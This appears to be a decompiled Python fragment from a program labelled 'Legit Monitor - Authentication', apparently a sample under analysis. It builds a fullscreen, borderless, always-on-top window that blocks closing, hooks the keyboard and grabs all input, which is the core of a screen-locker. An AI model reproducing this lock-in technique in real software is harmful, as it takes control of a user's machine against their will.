# Decompiled function fragment. Requires its original module context.
def __init__(self):
    self.session_id = None
    ctk.set_appearance_mode('Dark')
    ctk.set_default_color_theme('blue')
    self.root = ctk.CTk()
    self.root.title('Legit Monitor - Authentication')
    self.root.configure(fg_color='#0e1621')
    screen_width = self.root.winfo_screenwidth()
    screen_height = self.root.winfo_screenheight()
    self.root.geometry(str(screen_width) + 'x' + str(screen_height) + '+0+0')
    self.root.overrideredirect(True)
    self.root.attributes('-topmost', True)
    self.root.protocol('WM_DELETE_WINDOW', self.disable_event)
    self.root.attributes('-alpha', 1.0)
    self.keyboard_hook = WindowsKeyboardHook()
    self.keyboard_hook.install()
    self.root.focus_force()
    self.root.grab_set()
    self.root.after(500, self.pin_to_desktops)
    return None
